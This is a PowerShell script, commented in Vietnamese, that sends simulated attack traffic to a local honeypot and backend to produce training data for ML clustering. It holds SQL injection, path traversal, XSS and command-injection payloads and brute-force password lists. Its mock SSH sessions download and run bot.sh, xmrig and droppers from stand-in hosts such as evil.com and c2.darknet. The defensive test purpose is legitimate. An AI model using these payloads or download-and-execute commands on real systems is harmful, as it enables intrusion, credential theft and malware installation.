# ==============================================================================
# Script: scripts/ml/simulate_attacks.ps1
# Mục đích: Sinh traffic giả lập đa dạng hành vi vào Honeypot Network
#
# LƯU Ý QUAN TRỌNG:
# Đây là dữ liệu GIẢ LẬP (Synthetic / Simulation Data) nhằm mục đích kiểm thử
# toàn bộ luồng pipeline và tạo các cụm hành vi mẫu (Behavioral Clusters) phục vụ
# đề tài ML&DM (K-Means, DBSCAN, Anomaly Detection).
# ĐÂY KHÔNG PHẢI LÀ DATASET TẤN CÔNG THỰC TẾ THU THẬP TỪ INTERNET.
# ==============================================================================

param(
    [string]$BackendURL = "http://localhost:9090",
    [string]$HttpHoneypotURL = "http://localhost:8080"
)

$ErrorActionPreference = "SilentlyContinue"

Write-Host "=================================================================" -ForegroundColor Green
Write-Host " [ML SIMULATOR] BẮT ĐẦU SINH DỮ LIỆU TẤN CÔNG GIẢ LẬP HỆ THỐNG" -ForegroundColor Green
Write-Host " Backend Target:      $BackendURL" -ForegroundColor Yellow
Write-Host " HTTP Honeypot:       $HttpHoneypotURL" -ForegroundColor Yellow
Write-Host " Ghi chú: Dữ liệu giả lập test pipeline & tạo cụm mẫu cho ML" -ForegroundColor DarkGray
Write-Host "=================================================================" -ForegroundColor Green

# ------------------------------------------------------------------------------
# HÀM PHỤ TRỢ: Gửi sự kiện SSH trực tiếp vào Backend Ingestion Pipeline
# Giúp mô phỏng chính xác hành vi SSH theo từng cụm mà không bị chặn bởi prompt pass của Windows
# ------------------------------------------------------------------------------
function Send-SSHEvent {
    param(
        [string]$SourceIP,
        [int]$SourcePort,
        [string]$User,
        [string]$Password,
        [string]$ClientVer,
        [string]$Commands,
        [string]$Timestamp = (Get-Date).ToUniversalTime().ToString("yyyy-MM-ddTHH:mm:ssZ")
    )

    $event = @{
        type           = "ssh"
        timestamp      = $Timestamp
        source_ip      = $SourceIP
        source_port    = $SourcePort
        dest_port      = 2222
        protocol       = "tcp"
        ssh_user       = $User
        ssh_password   = $Password
        ssh_client_ver = $ClientVer
        ssh_commands   = $Commands
    } | ConvertTo-Json

    try {
        Invoke-RestMethod -Uri "$BackendURL/api/events" -Method Post -Body $event -ContentType "application/json" | Out-Null
    } catch {
        Write-Host "[-] Lỗi gửi event SSH về backend: $_" -ForegroundColor Red
    }
}

# ==============================================================================
# PHẦN 1: TẤN CÔNG DỊCH VỤ HTTP (Gửi trực tiếp qua port 8080 của HTTP Honeypot)
# ==============================================================================

Write-Host "`n>>> [CỤM HTTP 1] Brute Force / Credential Guessing..." -ForegroundColor Cyan
$httpUsers = @("admin", "root", "administrator", "wp-admin", "manager")
$httpPasses = @("admin", "password", "123456", "toor", "12345678", "admin@123")

foreach ($u in $httpUsers) {
    foreach ($p in $httpPasses) {
        $body = "username=${u}&password=${p}"
        Invoke-WebRequest -Uri "$HttpHoneypotURL/wp-login.php" -Method Post -Body $body -ContentType "application/x-www-form-urlencoded" -UseBasicParsing | Out-Null
        Write-Host "  [HTTP-BF] $u:$p" -ForegroundColor Gray
    }
}

Write-Host "`n>>> [CỤM HTTP 2] Web Exploitation — SQL Injection (SQLi)..." -ForegroundColor Cyan
$sqliPayloads = @(
    "username=admin&password=' OR '1'='1",
    "username=admin&password=' OR 1=1--",
    "username=admin' UNION SELECT null, username, password FROM users--"
)
foreach ($payload in $sqliPayloads) {
    Invoke-WebRequest -Uri "$HttpHoneypotURL/login" -Method Post -Body $payload -ContentType "application/x-www-form-urlencoded" -UseBasicParsing | Out-Null
}
Invoke-WebRequest -Uri "$HttpHoneypotURL/search?q=' UNION SELECT 1,2,3--" -Method Get -UseBasicParsing | Out-Null
Invoke-WebRequest -Uri "$HttpHoneypotURL/search?q=1; DROP TABLE users;--" -Method Get -UseBasicParsing | Out-Null
Write-Host "  [SQLi] Đã gửi 5 payload SQL Injection" -ForegroundColor Yellow

Write-Host "`n>>> [CỤM HTTP 3] Web Exploitation — Path / Directory Traversal..." -ForegroundColor Cyan
$traversals = @(
    "/../../../../etc/passwd",
    "/..%2f..%2f..%2fetc/passwd",
    "/static/..%2f..%2f..%2fetc/shadow",
    "/view?file=../../../../windows/win.ini",
    "/images/../../../../etc/hosts"
)
foreach ($path in $traversals) {
    Invoke-WebRequest -Uri "$HttpHoneypotURL$path" -Method Get -UseBasicParsing | Out-Null
    Write-Host "  [Traversal] Đường dẫn: $path" -ForegroundColor Gray
}

Write-Host "`n>>> [CỤM HTTP 4] Web Exploitation — Command Injection (RCE)..." -ForegroundColor Cyan
$cmdPayloads = @(
    "cmd=;cat /etc/passwd",
    "search=;whoami;id",
    "ping=127.0.0.1;wget http://evil.com/shell.sh"
)
foreach ($cmd in $cmdPayloads) {
    Invoke-WebRequest -Uri "$HttpHoneypotURL/admin" -Method Post -Body $cmd -ContentType "application/x-www-form-urlencoded" -UseBasicParsing | Out-Null
    Write-Host "  [CMD-Inj] Payload: $cmd" -ForegroundColor Gray
}

Write-Host "`n>>> [CỤM HTTP 5] Web Reconnaissance — Automated Scanner & Sensitive Files..." -ForegroundColor Cyan
$scanPaths = @("/admin", "/phpmyadmin", "/.env", "/wp-admin", "/config.php", "/manager", "/actuator/health", "/api/v1/users")
$scannerUAs = @("sqlmap/1.5-dev", "nikto/2.1.6", "Mozilla/5.0 (compatible; Nmap Scripting Engine)")

for ($i = 0; $i -lt $scanPaths.Count; $i++) {
    $ua = $scannerUAs[$i % $scannerUAs.Count]
    $p = $scanPaths[$i]
    Invoke-WebRequest -Uri "$HttpHoneypotURL$p" -Method Get -UserAgent $ua -UseBasicParsing | Out-Null
    Write-Host "  [Scan] Đường dẫn: $p (UA: $ua)" -ForegroundColor Gray
}

Write-Host "`n>>> [CỤM HTTP 6] Web Exploitation — Cross-Site Scripting (XSS)..." -ForegroundColor Cyan
Invoke-WebRequest -Uri "$HttpHoneypotURL/search?q=<script>alert(document.cookie)</script>" -Method Get -UseBasicParsing | Out-Null
Invoke-WebRequest -Uri "$HttpHoneypotURL/admin" -Method Post -Body "name=<img onerror=alert(1) src=x>" -ContentType "application/x-www-form-urlencoded" -UseBasicParsing | Out-Null
Write-Host "  [XSS] Đã gửi các payload thẻ Script và Event Handler" -ForegroundColor Yellow

# ==============================================================================
# PHẦN 2: TẤN CÔNG DỊCH VỤ SSH (Mô phỏng 4 nhóm hành vi rõ rệt phục vụ Phân Cụm ML)
# ==============================================================================

Write-Host "`n>>> [CỤM SSH 1] Botnet Brute-Force Đơn Thuần (Nhiều IP, chỉ thử pass rồi thoát)..." -ForegroundColor Magenta
$bfIPs = @("192.168.10.15", "192.168.10.16", "192.168.10.17", "10.50.1.20")
$sshUsers = @("root", "admin", "test", "oracle", "postgres")
$sshPasses = @("123456", "password", "admin123", "root", "toor", "qwerty")

foreach ($ip in $bfIPs) {
    for ($k = 0; $k -lt 4; $k++) {
        $u = $sshUsers[(Get-Random -Maximum $sshUsers.Count)]
        $p = $sshPasses[(Get-Random -Maximum $sshPasses.Count)]
        Send-SSHEvent -SourceIP $ip -SourcePort (Get-Random -Minimum 30000 -Maximum 60000) `
            -User $u -Password $p -ClientVer "SSH-2.0-libssh_0.9.5" -Commands ""
    }
}
Write-Host "  [SSH-BF] Đã sinh 16 phiên brute force không gõ lệnh" -ForegroundColor Gray

Write-Host "`n>>> [CỤM SSH 2] Reconnaissance Attacker (Đăng nhập và gõ lệnh thám sát hệ thống)..." -ForegroundColor Magenta
$reconIP = "185.220.101.5"
$reconSessions = @(
    @{ User = "root"; Pass = "toor"; Cmds = "whoami`nid`nuname -a`npwd`nexit" },
    @{ User = "root"; Pass = "admin"; Cmds = "cat /etc/passwd`ncat /etc/shadow`nhostname`nexit" },
    @{ User = "ubuntu"; Pass = "ubuntu"; Cmds = "uname -a`nwhoami`nls -la`nexit" }
)
foreach ($s in $reconSessions) {
    Send-SSHEvent -SourceIP $reconIP -SourcePort (Get-Random -Minimum 30000 -Maximum 60000) `
        -User $s.User -Password $s.Pass -ClientVer "SSH-2.0-OpenSSH_8.2p1" -Commands $s.Cmds
    Write-Host "  [SSH-Recon] $reconIP thực thi các lệnh thám sát hệ thống" -ForegroundColor Gray
}

Write-Host "`n>>> [CỤM SSH 3] Malware Dropper / Botnet C2 (Đăng nhập và tải mã độc/miner)..." -ForegroundColor Magenta
$malwareIP = "45.142.214.88"
$malwareSessions = @(
    @{ User = "root"; Pass = "123456"; Cmds = "cd /tmp`nwget http://evil-malware.cc/bot.sh`nchmod +x bot.sh`n./bot.sh`nexit" },
    @{ User = "admin"; Pass = "admin123"; Cmds = "curl -O http://miner-pool.xyz/xmrig`nchmod 777 xmrig`n./xmrig`nexit" },
    @{ User = "root"; Pass = "root"; Cmds = "wget http://c2.darknet/dropper.elf`nchmod +x dropper.elf`n./dropper.elf`nexit" }
)
foreach ($s in $malwareSessions) {
    Send-SSHEvent -SourceIP $malwareIP -SourcePort (Get-Random -Minimum 30000 -Maximum 60000) `
        -User $s.User -Password $s.Pass -ClientVer "SSH-2.0-Go" -Commands $s.Cmds
    Write-Host "  [SSH-Malware] $malwareIP thực thi chuỗi lệnh tải & kích hoạt C2" -ForegroundColor Gray
}

Write-Host "`n>>> [CỤM SSH 4] Sophisticated Multi-Service Attacker (Tấn công cả HTTP lẫn SSH)..." -ForegroundColor Magenta
$aptIP = "194.26.29.111"
# 1 request HTTP dò trước
Invoke-WebRequest -Uri "$HttpHoneypotURL/.env" -Method Get -Headers @{ "X-Forwarded-For" = $aptIP } -UseBasicParsing | Out-Null
# Sau đó thử SSH với password tìm được trong .env
Send-SSHEvent -SourceIP $aptIP -SourcePort 45521 `
    -User "root" -Password "root_secret_pass" -ClientVer "SSH-2.0-OpenSSH_8.9p1" `
    -Commands "whoami`ncat /etc/passwd`nwget http://c2.apt-group.org/implant`nchmod +x implant`n./implant`nexit"
Write-Host "  [Multi-Service] $aptIP dò HTTP trước rồi đăng nhập SSH gõ chuỗi lệnh nâng cao" -ForegroundColor Yellow

# ==============================================================================
# TỔNG KẾT & KIỂM TRA
# ==============================================================================
Write-Host "`n=================================================================" -ForegroundColor Green
Write-Host " [ML SIMULATOR] HOÀN TẤT SINH DATA GIẢ LẬP!" -ForegroundColor Green
Write-Host " Dữ liệu đã được nạp qua Ingestion Channel vào PostgreSQL." -ForegroundColor Green
Write-Host " Hãy mở Dashboard kiểm tra: $BackendURL/" -ForegroundColor Cyan
Write-Host " Kiểm tra số liệu API:      $BackendURL/api/stats" -ForegroundColor Cyan
Write-Host "=================================================================" -ForegroundColor Green

